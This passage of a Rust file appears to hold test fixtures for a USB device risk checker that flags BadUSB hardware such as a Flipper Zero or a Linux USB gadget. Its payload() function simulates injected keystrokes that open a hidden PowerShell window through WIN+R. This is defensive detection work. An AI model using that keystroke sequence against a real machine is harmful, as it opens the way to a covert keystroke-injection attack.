        None,
    ));
    r.nodes = vec![
        node(
            RECEIVER,
            0,
            "USB Composite Device",
            "USB",
            Some("usbccgp"),
            &[],
        ),
        node(
            "HID\\VID_046D&PID_C52B&MI_00\\DEMO&0&0000",
            1,
            "HID Keyboard Device",
            "Keyboard",
            Some("kbdhid"),
            &[(
                IfaceClass::Keyboard,
                "\\\\?\\HID#VID_046D&PID_C52B&MI_00#demo#{884b96c3-56ef-11d1-bc8c-00a0c91405dd}",
            )],
        ),
        node(
            "HID\\VID_046D&PID_C52B&MI_01\\DEMO&0&0000",
            1,
            "HID-compliant mouse",
            "Mouse",
            Some("mouhid"),
            &[(
                IfaceClass::Mouse,
                "\\\\?\\HID#VID_046D&PID_C52B&MI_01#demo#{378de44c-56ef-11d1-bc8c-00a0c91405dd}",
            )],
        ),
    ];
    surfaces_of(r);
}

fn camera_report(r: &mut DeviceReport) {
    set_ids(
        r,
        0x04F2,
        0xB71A,
        0x0017,
        "Chicony",
        "Integrated Camera",
        None,
    );
    r.usb = Some(usb(
        device_raw(0x0200, 0xEF, 0x04F2, 0xB71A, 0x0017, 64),
        config_raw(&[(0x0E, 1, 0, &[(0x83, 3, 16, 6)]), (0x0E, 2, 0, &[])], 500),
        Speed::High,
        5,
        "Chicony",
        "Integrated Camera",
        None,
    ));
    r.nodes = vec![node(
        CAMERA,
        0,
        "Integrated Camera",
        "Camera",
        Some("usbvideo"),
        &[],
    )];
}

fn bluetooth_report(r: &mut DeviceReport) {
    set_ids(
        r,
        0x8087,
        0x0033,
        0x0000,
        "Intel",
        "Wireless Bluetooth",
        None,
    );
    r.usb = Some(usb(
        device_raw(0x0200, 0xE0, 0x8087, 0x0033, 0, 64),
        config_raw(&[(0xE0, 1, 1, &[(0x81, 3, 64, 1), (0x02, 2, 64, 0)])], 100),
        Speed::Full,
        10,
        "Intel",
        "Wireless Bluetooth",
        None,
    ));
    r.nodes = vec![node(
        BLUETOOTH,
        0,
        "Intel Wireless Bluetooth",
        "Bluetooth",
        Some("BTHUSB"),
        &[],
    )];
}

// ------------------------------------------------------------------ what the Flipper typed

/// WIN+R, `powershell -w hidden -nop`, ENTER: typed 8 ms apart, like an injector does.
fn payload() -> Vec<KeyEvent> {
    let mut out = Vec::new();
    let mut t = 1_000_000u64;
    let mut key = |vk: u16, up: bool, out: &mut Vec<KeyEvent>| {
        t += if up { 3 } else { 5 };
        out.push(KeyEvent {
            vk,
            scan: 0,
            flags: 0,
            up,
            injected: false,
            time: t as u32,
            tick: t,
        });
    };
    key(0x5B, false, &mut out);
    key(b'R' as u16, false, &mut out);
    key(b'R' as u16, true, &mut out);
    key(0x5B, true, &mut out);
    for ch in "powershell -w hidden -nop".chars() {
        let vk = match ch {
            ' ' => 0x20,
            '-' => 0xBD,
            c => c.to_ascii_uppercase() as u16,
        };
        key(vk, false, &mut out);
        key(vk, true, &mut out);
    }
    key(0x0D, false, &mut out);
    key(0x0D, true, &mut out);
    out
}

#[cfg(test)]
mod verdict_tests {
    use super::*;
    use crate::device::risk::Level;

    fn held(f: impl FnOnce(&mut DeviceReport)) -> Arc<DeviceReport> {
        report("USB\\VID_FFFF&PID_FFFF\\TEST", &Behaviour::default(), |r| {
            f(r);
            r.driverless = true;
        })
    }

    #[test]
    fn a_wifi_card_and_an_unidentified_device_are_never_clean() {
        // A Realtek Wi-Fi card: vendor-specific everything, named only by its ID and strings.
        let wifi = held(|r| {
            set_ids(
                r,
                0x0BDA,
                0x8812,
                0x0200,
                "Realtek",
                "802.11ac WLAN Adapter",
                Some("00e04c000001"),
            );
            r.usb = Some(usb(
                device_raw(0x0210, 0, 0x0BDA, 0x8812, 0x0200, 64),
                config_raw(
                    &[(0xFF, 0xFF, 0xFF, &[(0x81, 2, 512, 0), (0x02, 2, 512, 0)])],
                    500,
                ),
                Speed::High,
                3,
                "Realtek",
                "802.11ac WLAN Adapter",
                Some("00e04c000001"),
            ));
        });
        assert!(wifi.risk.level >= Level::Caution, "{:?}", wifi.risk);
        assert!(
            wifi.risk
                .reasons
                .iter()
                .any(|x| x.text.starts_with("Wi-Fi adapter"))
        );
        assert!(!wifi.risk.summary.starts_with("Nothing"));
        // The same, with nothing that says what it is.
        let unknown = held(|r| {
            set_ids(r, 0x1209, 0x7777, 1, "ACME", "Device", None);
            r.usb = Some(usb(
                device_raw(0x0200, 0, 0x1209, 0x7777, 1, 64),
                config_raw(&[(0xFF, 0, 0, &[(0x81, 2, 512, 0)])], 100),
                Speed::High,
                3,
                "ACME",
                "Device",
                None,
            ));
        });
        assert!(unknown.risk.level >= Level::Caution, "{:?}", unknown.risk);
        assert!(
            unknown.risk.summary.starts_with("Unidentified"),
            "{}",
            unknown.risk.summary
        );
    }

    #[test]
    fn a_flipper_badusb_default_is_named_whatever_id_it_borrows() {
        // Logitech's 046D:C529, no serial, self-powered 500 mA, one boot keyboard with 16-byte
        // interrupt IN and OUT endpoints.
        let f = held(|r| {
            set_ids(
                r,
                0x046D,
                0xC529,
                0x0100,
                "Flipper Devices Inc.",
                "Flipper Zero",
                None,
            );
            let mut cfg = config_raw(&[(0x03, 1, 1, &[(0x81, 3, 16, 2), (0x01, 3, 16, 2)])], 500);
            cfg[7] = 0xC0; // self-powered
            r.usb = Some(usb(
                device_raw(0x0200, 0, 0x046D, 0xC529, 0x0100, 64),
                cfg,
                Speed::Full,
                3,
                "Flipper Devices Inc.",
                "Flipper Zero",
                None,
            ));
        });
        assert!(
            f.risk
                .reasons
                .iter()
                .any(|x| x.text.starts_with("Matches the Flipper Zero")),
            "{:?}",
            f.risk.reasons
        );
        assert!(f.risk.level >= Level::Caution);
        // Linux gadget leftovers.
        let g = held(|r| {
            let m = "Linux 5.10.17+ with 20980000.usb";
            set_ids(
                r,
                0x1D6B,
                0x0104,
                0x0510,
                m,
                "Multifunction Composite Gadget",
                None,
            );
            r.usb = Some(usb(
                device_raw(0x0200, 0xEF, 0x1D6B, 0x0104, 0x0510, 64),
                config_raw(
                    &[
                        (0x02, 0x06, 0, &[(0x81, 3, 16, 9)]),
                        (0x0A, 0, 0, &[(0x82, 2, 512, 0), (0x02, 2, 512, 0)]),
                    ],
                    500,
                ),
                Speed::High,
                3,
                m,
                "Multifunction Composite Gadget",
                None,
            ));
        });
        assert!(
            g.risk
                .reasons
                .iter()
                .any(|x| x.text.starts_with("Runs Linux's USB gadget stack"))
        );
        assert!(
            g.risk.reasons.iter().any(|x| x.text.contains("1D6B:0104")),
            "{:?}",
            g.risk.reasons
        );
    }
}
